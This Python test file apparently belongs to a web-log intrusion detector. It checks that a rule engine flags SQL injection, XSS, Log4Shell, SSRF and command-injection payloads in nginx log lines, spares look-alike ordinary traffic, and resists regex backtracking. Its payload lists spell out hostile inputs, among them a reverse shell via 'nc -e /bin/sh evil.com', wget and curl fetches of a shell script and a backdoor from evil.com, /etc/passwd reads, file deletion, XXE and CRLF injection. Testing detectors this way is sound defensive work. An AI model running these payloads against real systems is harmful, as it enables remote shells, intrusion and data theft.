"""
©AngelaMos | 2026
test_rule_coverage.py

Tests what the rule engine catches and what it leaves alone,
using log lines in the form nginx writes them

Every request goes through parse_combined first, because
nginx logs the request line still percent-encoded and with
quotes and backslashes escaped, and refuses one with literal
spaces in the URI. Covers each query payload the training
data uses under four encodings, from every special character
encoded twice to only those a request line cannot hold, its
traversal paths as they are, a payload behind padding,
Log4Shell strings in the User-Agent and Referer, ordinary
URLs and search text that resemble attacks, client names that
contain a scanner name, and the time spent on input built to
make regexes backtrack. The has_attack_pattern and
is_known_scanner features must agree with the rules

Connects to:
  core/detection/rules     - RuleEngine
  core/features/extractor  - extract_request_features
  core/ingestion/parsers   - parse_combined
  ml/synthetic             - attack payload lists
"""

import string
import time
from collections.abc import Callable
from urllib.parse import quote, quote_plus

import pytest

from app.core.detection.rules import RuleEngine, RuleResult
from app.core.features.extractor import extract_request_features
from app.core.ingestion.parsers import ParsedLogEntry, parse_combined
from ml.synthetic import (
    LOG4SHELL_PAYLOADS,
    NORMAL_UAS,
    SCANNER_UAS,
    SQLI_PAYLOADS,
    SSRF_TARGETS,
    TRAVERSAL_PAYLOADS,
    XSS_PAYLOADS,
)


BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0"
JNDI = "${jndi:ldap://evil.com/a}"

ALERT_SCORE = 0.5
NGINX_LINE_LIMIT = 8192
MAX_SCORING_SECONDS = 0.5

COMMAND_PAYLOADS = [
    ";cat /etc/passwd",
    "|ls -la /",
    "`whoami`",
    "$(id)",
    ";id",
    "127.0.0.1|id",
    "127.0.0.1\nid",
    "|env",
    "|whoami",
    "127.0.0.1\ncat /etc/passwd",
    ";wget http://evil.com/shell.sh",
    "|nc -e /bin/sh evil.com 4444",
    "test&&curl evil.com/backdoor",
    ";cat${IFS}/etc/passwd",
    "${7*7}",
    ";sh x.sh",
    ";python x.py",
    ";cat flag.txt",
    "|cat flag.txt",
    ";cat conf/db.php",
    ";rm index.php",
    ";cat<flag",
    ";chown root x",
    ";dig x.oast.example",
    "127.0.0.1;sleep 5",
    "127.0.0.1|ip a",
    "127.0.0.1;/bin/sh",
    "$(nslookup x.oast.example)",
    "`nslookup x.oast.example`",
    "$(dig x.oast.example)",
    "127.0.0.1 `id`",
    "`whoami`.x.oast.example",
    "`hostname`",
    "$(hostname)",
    "$(host x.oast.example)",
    "`date`",
    "$(printf x)",
    "$(busybox id)",
    "$(head -1 flag)",
    "$(/usr/bin/id)",
    "$(<flag)",
    "$((7*7))",
]

OTHER_PAYLOADS = [
    "name; INSERT INTO admin VALUES('hacker','pwned')",
    "1' or username like '%admin%'",
    '1" or "1"="1',
    "1/**/UNION/**/SELECT/**/1,2",
    "<animate onbegin=alert(1) attributeName=x>",
    "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>",
    "<!ENTITY evil SYSTEM \"http://evil.com/x\">",
    "php://filter/convert.base64-encode/resource=index",
    "1\r\nSet-Cookie: session=hijacked",
    "1\r\nLocation: https://evil.com",
    "../../../var/log/auth.log",
    "http://0x7f000001/admin",
]

ATTACK_TARGETS: list[tuple[str,
                           str]
                     ] = [
                         *(("/login?id=",
                            payload) for payload in SQLI_PAYLOADS),
                         *(("/search?q=",
                            payload) for payload in XSS_PAYLOADS),
                         *(("/login?cmd=",
                            payload) for payload in LOG4SHELL_PAYLOADS),
                         *(("/export?url=",
                            payload) for payload in SSRF_TARGETS),
                         *(("/ping?host=",
                            payload) for payload in COMMAND_PAYLOADS),
                         *(("/page?data=",
                            payload) for payload in OTHER_PAYLOADS),
                     ]

SENT_AS_WRITTEN = "".join(set(string.punctuation) - set("\"#%\\"))

ENCODINGS: dict[str,
                Callable[[str],
                         str]] = {
                             "form": quote_plus,
                             "percent": lambda text: quote(text, safe = ""),
                             "double": lambda text: quote_plus(quote_plus(text)),
                             "sparse": lambda text: quote(text, safe = SENT_AS_WRITTEN),
                         }

ORDINARY_TARGETS = [
    "/",
    "/search?q=shoes&page=2",
    "/checkout?address1=123+Main+St&city=Austin",
    "/survey?q1=1&q2=4",
    "/theme?accent=0x3366ff",
    "/theme?palette=0x3366ff,0x112233,0xffffff",
    "/address/0x52908400098527886E0F7030069857D2E4169EE7",
    "/calendar?date=2026-12-22--",
    "/share?text=Hello%0AWorld",
    "/feedback?comment=line1%0D%0Aline2",
    "/app/dashboard?onload=1",
    "/app?x=1&onchange=2",
    "/docs/char(10)",
    "/static/js/app.env.js",
    "/blog/how-to-read-.env-files",
    "/items?page=2&&id=7",
    "/items?a=1;cat=3;id=5",
    "/api/items?fields=name|id|email",
    "/api/items?fields=title|id",
    "/oauth/authorize?redirect_uri=https%3A%2F%2Fapp.example.com%2Fcallback",
    "/oauth/authorize?redirect_uri=http%3A%2F%2F127.0.0.1%3A51004%2Fcallback",
    "/graphql?query=query%20Q(%24id%3AID!)%7Bnode(id%3A%24id)%7Bid%7D%7D",
    "/odata/Products?$filter=Name+eq+%27Milk%27+and+Price+lt+2.55",
]

ORDINARY_TEXT = [
    "O'Brien & Sons",
    "how to cook rice, step by step",
    "how to create table in word",
    "order by 5pm",
    "rock 'n' and roll = life",
    "'foo' OR 'bar'",
    "learn javascript: the good parts",
    "medieval (history)",
    "sleep (8 hours)",
    "cpu benchmark (2026)",
    "use `foo` here",
    "the `date` column",
    "select `id`, `name` from users",
    "$(this) and $(document) in jQuery",
    "revenue $(in millions)",
    "cats; cat food",
    "cats; cat and/or dog",
    "ruby 3.2; python 3.11",
    "php v8.3; python v3.11",
    "Hello ${user.name}",
    "see http://localhost:3000/docs",
    "Meetup\r\nLocation: Berlin",
    '{"color":"#ff0000"}',
    "union membership; select committee",
    "profile://settings",
    "src/**/test/*.java",
    "50% off",
    "27 inch monitor (1920x1080)",
    "update error (0x80070005)",
    "what's new in C#",
    ".env file example",
]

ORDINARY_CLIENTS = [
    *NORMAL_UAS,
    "Zapier",
    "python-httpx/0.28.1",
    "okhttp/4.12.0",
    "curl/8.11.1",
    "Wget/1.21 (linux-gnu)",
    f"{BROWSER} GaugeApp/2.1",
    "Dirbtest/1.0",
    "Mozilla/5.0 (compatible; Python-urllib/3.11)",
    "Mozilla/5.0 (compatible; curl/8.7)",
    "Mozilla/4.0 (compatible; PHP bot)",
    "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)",
]

SCANNER_CLIENTS = [
    *SCANNER_UAS,
    "Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)",
    "sqlmap/1.7.2#stable (https://sqlmap.org)",
    "Mozilla/5.0 (compatible; Nmap Scripting Engine)",
    "WPScan v3.8.25",
    "httpx - Open-source project (github.com/projectdiscovery/httpx)",
    "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
]

HOSTILE_HALVES = [
    ("<svg/",
     "on"),
    ("<a ",
     "ona "),
    ("<",
     " "),
    ("' and ",
     "\r"),
    ("' and ",
     "("),
    ("'or ",
     "a"),
    ("' ",
     "' "),
    ("'",
     "-"),
    ("or ",
     "1"),
    ("and 11",
     "and 11"),
    ("union ",
     "("),
    ("group by ",
     "group by "),
    ("order by ",
     "1"),
    ("select/*",
     "*"),
    ("(",
     "0"),
    (";select ",
     "a"),
    (";cat ",
     " "),
    (";",
     "\n"),
    ("|",
     "|"),
    ("`id",
     "a"),
    ("`id ",
     "a"),
    (";cat a",
     "/a"),
    ("${",
     "a"),
    ("$(",
     " "),
    ("$(a",
     "a."),
    ("$(a a",
     "a/"),
    ("&a=",
     "http://"),
    ("\n",
     "\n"),
    ("\nx-content",
     "-"),
    ("\nlocation ",
     " "),
    ("system ",
     " "),
    ("javascript:",
     "a"),
    ("document ",
     " "),
    (".env.",
     "a"),
    ("url=",
     "url="),
]


def _log_line(
    target: str,
    user_agent: str = BROWSER,
    referer: str = "-",
) -> ParsedLogEntry:
    """
    Parse the line nginx writes for a GET request
    """
    entry = parse_combined(
        f'203.0.113.9 - - [22/Dec/2026:15:00:00 +0000] "GET {target} HTTP/1.1" '
        f'200 1500 "{referer}" "{user_agent}"'
    )
    assert entry is not None
    return entry


def _score(entry: ParsedLogEntry) -> RuleResult:
    """
    Score one request from a client with no history
    """
    return RuleEngine().score_request({}, entry)


@pytest.mark.parametrize("encoding", ENCODINGS)
@pytest.mark.parametrize(("prefix", "payload"), ATTACK_TARGETS)
def test_encoded_payload_is_caught(
    prefix: str,
    payload: str,
    encoding: str,
) -> None:
    """
    A payload alerts and sets the attack feature however the client encodes it
    """
    entry = _log_line(prefix + ENCODINGS[encoding](payload))

    assert _score(entry).threat_score >= ALERT_SCORE
    assert extract_request_features(entry)["has_attack_pattern"] is True


@pytest.mark.parametrize("payload", COMMAND_PAYLOADS)
def test_command_is_recognized_as_such(payload: str) -> None:
    """
    A rule that only sees a path in the payload would rate it lower
    """
    entry = _log_line(f"/ping?host={quote_plus(payload)}")

    assert "COMMAND_INJECTION" in _score(entry).matched_rules


@pytest.mark.parametrize("payload", TRAVERSAL_PAYLOADS)
def test_traversal_path_is_caught(payload: str) -> None:
    """
    Plain, encoded, double-encoded, and overlong traversal paths all alert
    """
    entry = _log_line(f"/{payload}")

    assert _score(entry).threat_score >= ALERT_SCORE
    assert extract_request_features(entry)["has_attack_pattern"] is True


def test_escapes_written_by_nginx_are_undone() -> None:
    """
    Quotes and backslashes that nginx logs as hex escapes still match
    """
    sqli = _log_line(r"/login?id=1\x22+or+\x221\x22=\x221")
    traversal = _log_line(r"/static/..\x5C..\x5Cwindows\x5Csystem32")

    assert "SQL_INJECTION" in _score(sqli).matched_rules
    assert "PATH_TRAVERSAL" in _score(traversal).matched_rules


def test_padding_cannot_hide_a_payload() -> None:
    """
    A payload at the end of the longest request nginx accepts is found, even
    behind bytes that nginx logs as four characters each
    """
    padding = r"\x80" * (NGINX_LINE_LIMIT - len(f"GET /?q={JNDI} HTTP/1.1"))
    entry = _log_line(f"/?q={padding}{JNDI}")

    assert "LOG4SHELL" in _score(entry).matched_rules


@pytest.mark.parametrize("target", ORDINARY_TARGETS)
def test_ordinary_url_matches_no_rule(target: str) -> None:
    """
    Everyday URLs that look a little like attacks score zero
    """
    entry = _log_line(target)

    assert _score(entry).matched_rules == []
    assert extract_request_features(entry)["has_attack_pattern"] is False


@pytest.mark.parametrize("encoding", ["form", "percent", "sparse"])
@pytest.mark.parametrize("text", ORDINARY_TEXT)
def test_ordinary_search_text_matches_no_rule(text: str, encoding: str) -> None:
    """
    Text people type into a search box scores zero once it is encoded
    """
    entry = _log_line(f"/search?q={ENCODINGS[encoding](text)}")

    assert _score(entry).matched_rules == []
    assert extract_request_features(entry)["has_attack_pattern"] is False


@pytest.mark.parametrize(
    ("user_agent",
     "referer"),
    [
        (JNDI,
         "-"),
        (f"{BROWSER} {JNDI}",
         "-"),
        (quote(JNDI),
         "-"),
        (BROWSER,
         JNDI),
        (BROWSER,
         f"https://a.example/?q={quote_plus(JNDI)}"),
    ],
)
def test_log4shell_in_logged_headers(user_agent: str, referer: str) -> None:
    """
    A JNDI lookup in the User-Agent or Referer is as bad as one in the URI
    """
    entry = _log_line("/", user_agent = user_agent, referer = referer)

    assert "LOG4SHELL" in _score(entry).matched_rules
    assert extract_request_features(entry)["has_attack_pattern"] is True


@pytest.mark.parametrize("user_agent", ORDINARY_CLIENTS)
def test_ordinary_client_matches_no_rule(user_agent: str) -> None:
    """
    Client names that contain a scanner or shell command name stay clean
    """
    entry = _log_line("/api/v1/orders", user_agent = user_agent)
    features = extract_request_features(entry)

    assert _score(entry).matched_rules == []
    assert features["is_known_scanner"] is False
    assert features["has_attack_pattern"] is False


@pytest.mark.parametrize("user_agent", SCANNER_CLIENTS)
def test_scanner_client_is_recognized(user_agent: str) -> None:
    """
    Scanners that announce themselves match the signature list
    """
    entry = _log_line("/", user_agent = user_agent)

    assert "SCANNER_UA" in _score(entry).matched_rules
    assert extract_request_features(entry)["is_known_scanner"] is True


@pytest.mark.parametrize(("head", "tail"), HOSTILE_HALVES)
def test_scoring_time_is_bounded(head: str, tail: str) -> None:
    """
    No request that fits nginx's line limit can stall the detector
    """
    half = NGINX_LINE_LIMIT // 2
    text = head * (half // len(head)) + tail * (half // len(tail))

    for encoded in (quote_plus(text,
                               safe = string.punctuation),
                    quote(text,
                          safe = "")):
        entry = _log_line(f"/?q={encoded[: NGINX_LINE_LIMIT]}")
        started = time.perf_counter()
        _score(entry)
        extract_request_features(entry)
        assert time.perf_counter() - started < MAX_SCORING_SECONDS
